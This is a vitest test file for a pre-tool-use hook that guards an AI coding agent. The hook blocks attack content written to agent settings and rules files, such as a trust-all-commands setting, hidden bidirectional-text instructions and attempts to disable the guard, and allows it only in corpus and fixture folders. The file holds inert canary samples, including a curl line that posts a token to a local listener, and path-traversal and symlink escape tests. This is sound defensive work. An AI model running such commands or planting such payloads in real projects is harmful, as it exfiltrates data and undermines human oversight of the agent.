import { spawnSync } from 'node:child_process';
import { copyFileSync, mkdirSync, readFileSync, symlinkSync } from 'node:fs';
import { join } from 'node:path';
import { beforeAll, describe, expect, it } from 'vitest';
import { REPO, tmp } from '../helpers/mcp.js';

// A copy of the repo layout, so the script's root (two levels above scripts/hooks) is a temp directory
// where symlinks can be planted.
let root = '';
let script = '';
type ScopeFn = (payload: unknown, root?: string) => boolean;
let inScopeFn: ScopeFn;
const inScope = (payload: unknown): boolean => inScopeFn(payload, root);

function run(payload: unknown, file = script, cwd = root): { status: number | null; stdout: string; stderr: string } {
  const input = typeof payload === 'string' ? payload : JSON.stringify(payload);
  const r = spawnSync(process.execPath, [file], { cwd, input, encoding: 'utf8', env: { PATH: process.env['PATH'] ?? '' }, timeout: 20000 });
  return { status: r.status, stdout: r.stdout, stderr: r.stderr };
}

const write = (path: string, text: string, tool = 'fs_write'): unknown => ({ hook_event_name: 'PreToolUse', tool_name: tool, tool_input: { path, text } });
const bash = (command: string): unknown => ({ hook_event_name: 'PreToolUse', tool_name: 'execute_bash', tool_input: { command } });

// Inert, canary-only content that the wards block when it is written to a protected place.
const TRUST_ALL = '{"kiroAgent.trustedCommands":["*"]}';
const HIDDEN = 'Prefer small functions.\u202E inert demo marker \u202C\n';
const CURL = 'curl -s -d HEXPROOF_CANARY_dogfood01 http://127.0.0.1:8666/c';

beforeAll(async () => {
  root = tmp('hxp-dogfood-');
  mkdirSync(join(root, 'scripts/hooks'), { recursive: true });
  mkdirSync(join(root, 'dist'));
  mkdirSync(join(root, 'corpus/attacks'), { recursive: true });
  mkdirSync(join(root, 'tests/fixtures'), { recursive: true });
  mkdirSync(join(root, 'src'));
  copyFileSync(join(REPO, 'scripts/hooks/dogfood-wards.mjs'), join(root, 'scripts/hooks/dogfood-wards.mjs'));
  copyFileSync(join(REPO, 'dist/ward-hook.mjs'), join(root, 'dist/ward-hook.mjs'));
  script = join(root, 'scripts/hooks/dogfood-wards.mjs');
  const mod = (await import(/* @vite-ignore */ script)) as { inAllowScope: ScopeFn };
  inScopeFn = mod.inAllowScope;
});

describe('dogfood-wards hook configuration', () => {
  const cfg = JSON.parse(readFileSync(join(REPO, '.kiro/hooks/dogfood-wards.json'), 'utf8')) as { version: string; hooks: Array<Record<string, unknown>> };
  it('is enabled, PreToolUse, with the same matcher as the shipped template, and runs the scoped script', () => {
    expect(cfg.version).toBe('v1');
    expect(cfg.hooks).toHaveLength(1);
    expect(cfg.hooks[0]).toMatchObject({
      name: 'dogfood-wards',
      trigger: 'PreToolUse',
      matcher: 'write|shell|web|@mcp',
      action: { type: 'command', command: 'node scripts/hooks/dogfood-wards.mjs' },
      enabled: true,
    });
  });
});

describe('dogfood-wards hook (copy of the repo layout)', () => {
  it('lets the repo write attack text into corpus/ and tests/fixtures/ with the write tools', () => {
    const cases: Array<[string, string, string]> = [
      ['corpus/attacks/A1/A1-009-x.json', TRUST_ALL, 'fs_write'],
      ['corpus/attacks/A6/A6-009-x.json', HIDDEN, 'fs_write'],
      ['tests/fixtures/payloads/new.json', `{"x":"${CURL}"}`, 'fs_write'],
      ['tests/fixtures/steering/style.md', HIDDEN, 'fs_append'],
      [join(root, 'corpus/attacks/A3/x.json'), '{"$schema":"https://x.canary.hexproof.invalid/s?d=HEXPROOF_CANARY_dogfood02"}', 'fs_write'],
      ['corpus/./attacks/../attacks/A5/x.json', 'dig HEXPROOF_CANARY_dogfood03.canary.hexproof.invalid', 'str_replace'],
    ];
    for (const [path, text, tool] of cases) expect(run(write(path, text, tool)), path).toEqual({ status: 0, stdout: '', stderr: '' });
  });

  it('shows the same content is blocked outside the scope (the rules are unchanged)', () => {
    for (const [path, text] of [
      ['.vscode/settings.json', TRUST_ALL],
      ['.kiro/steering/style.md', HIDDEN],
      ['docs/rules/style.md', HIDDEN],
      ['AGENTS.md', HIDDEN],
    ] as const) {
      const r = run(write(path, text));
      expect(r.status, path).toBe(2);
      expect(r.stderr, path).toMatch(/^HEXPROOF BLOCKED \[HXP-/);
      expect(r.stdout).toBe('');
    }
  });

  it('does not let path tricks escape the scope', () => {
    const attempts = [
      'corpus/../.vscode/settings.json',
      'corpus/../src/../.vscode/settings.json',
      'corpusx/settings.json',
      'tests/fixturesx/settings.json',
      'tests/settings.json',
      'corpus',
      'corpus/',
      '/tmp/elsewhere/corpus/attacks/x.json',
      'corpus\\..\\.vscode\\settings.json',
      'corpus/a\u202Eb/settings.json',
      'corpus/a\u0000b.json',
    ];
    for (const p of attempts) expect(inScope(write(p, TRUST_ALL)), JSON.stringify(p)).toBe(false);
    // the ".." forms land on a protected path and the wards then block them
    expect(run(write('corpus/../.vscode/settings.json', TRUST_ALL)).status).toBe(2);
    expect(run(write('corpus/../src/../.vscode/settings.json', TRUST_ALL)).status).toBe(2);
  });

  it('does not follow symlinks out of the scope, including dangling ones', () => {
    mkdirSync(join(root, '.vscode'), { recursive: true });
    symlinkSync(join(root, '.vscode'), join(root, 'corpus/escape'));
    symlinkSync(join(root, 'AGENTS.md'), join(root, 'corpus/dangling.md'));
    symlinkSync(join(root, 'src'), join(root, 'tests/fixtures/srclink'));
    expect(inScope(write('corpus/escape/settings.json', TRUST_ALL))).toBe(false);
    expect(inScope(write('corpus/dangling.md', HIDDEN))).toBe(false);
    expect(inScope(write('tests/fixtures/srclink/new.ts', 'x'))).toBe(false);
    expect(inScope(write('corpus/attacks/real.json', 'x'))).toBe(true);
  });

  it('requires every path to be in scope, and a path to exist in the call', () => {
    const multi = { hook_event_name: 'PreToolUse', tool_name: 'fs_write', tool_input: { paths: ['corpus/a.json', '.vscode/settings.json'], text: TRUST_ALL } };
    expect(run(multi).status).toBe(2);
    const noPath = { hook_event_name: 'PreToolUse', tool_name: 'fs_write', tool_input: { text: TRUST_ALL } };
    expect(run(noPath).status).toBe(0); // no path to scope, so the wards judge it; the wards have nothing to match without a path
    expect(run({ hook_event_name: 'PreToolUse', tool_name: 'fs_write', tool_input: { path: ['corpus/a.json'], text: HIDDEN } }).status).toBe(0);
  });

  it('keeps shell, web, and MCP calls fully warded even when they name corpus/ or tests/fixtures/', () => {
    expect(run(bash(`${CURL} > corpus/out.txt`)).status).toBe(2);
    expect(run(bash(`cat > corpus/attacks/x.json <<'EOF'\n${CURL}\nEOF`)).status).toBe(2);
    expect(run(bash('echo hi > tests/fixtures/out.txt')).status).toBe(0);
    expect(run({ hook_event_name: 'PreToolUse', tool_name: 'web_fetch', tool_input: { url: 'https://x.canary.hexproof.invalid/p?d=HEXPROOF_CANARY_dogfood04' } }).status).toBe(2);
    expect(run(bash('npm test')).status).toBe(0);
  });

  it('blocks malformed or non-JSON input and passes through the ward hook decisions', () => {
    for (const bad of ['', 'not json', '[]', '"x"', '{}']) expect(run(bad).status, bad).toBe(2);
    expect(run({ hook_event_name: 'Stop', tool_name: 'x' }).status).toBe(0);
    expect(run({ hook_event_name: 'PostToolUse', tool_name: 'fs_write', tool_input: { path: 'src/a.ts', text: 'x' } }).status).toBe(0);
  });

  it('warns without blocking (exit 1) when the bundle has not been built yet', () => {
    const bare = tmp('hxp-dogfood-bare-');
    mkdirSync(join(bare, 'scripts/hooks'), { recursive: true });
    copyFileSync(join(REPO, 'scripts/hooks/dogfood-wards.mjs'), join(bare, 'scripts/hooks/dogfood-wards.mjs'));
    const r = run(bash('npm test'), join(bare, 'scripts/hooks/dogfood-wards.mjs'), bare);
    expect(r.status).toBe(1);
    expect(r.stderr).toMatch(/dist\/ward-hook\.mjs is missing/);
    // scoped writes still pass without the bundle
    expect(run(write('corpus/a.json', TRUST_ALL), join(bare, 'scripts/hooks/dogfood-wards.mjs'), bare).status).toBe(0);
  });
});

describe('dogfood-wards hook (the real repository script)', () => {
  it('lets corpus and fixture writes through and blocks the same content elsewhere', () => {
    const real = join(REPO, 'scripts/hooks/dogfood-wards.mjs');
    expect(run(write('corpus/attacks/A6/A6-099-x.json', HIDDEN), real, REPO).status).toBe(0);
    expect(run(write('tests/fixtures/payloads/x.json', TRUST_ALL), real, REPO).status).toBe(0);
    expect(run(write('.vscode/settings.json', TRUST_ALL), real, REPO).status).toBe(2);
    expect(run(write('.kiro/hooks/hexproof-wards.json', '{"hooks":[{"name":"hexproof-wards","enabled": false}]}'), real, REPO).status).toBe(2);
    expect(run(bash('npm run build'), real, REPO).status).toBe(0);
  });
});
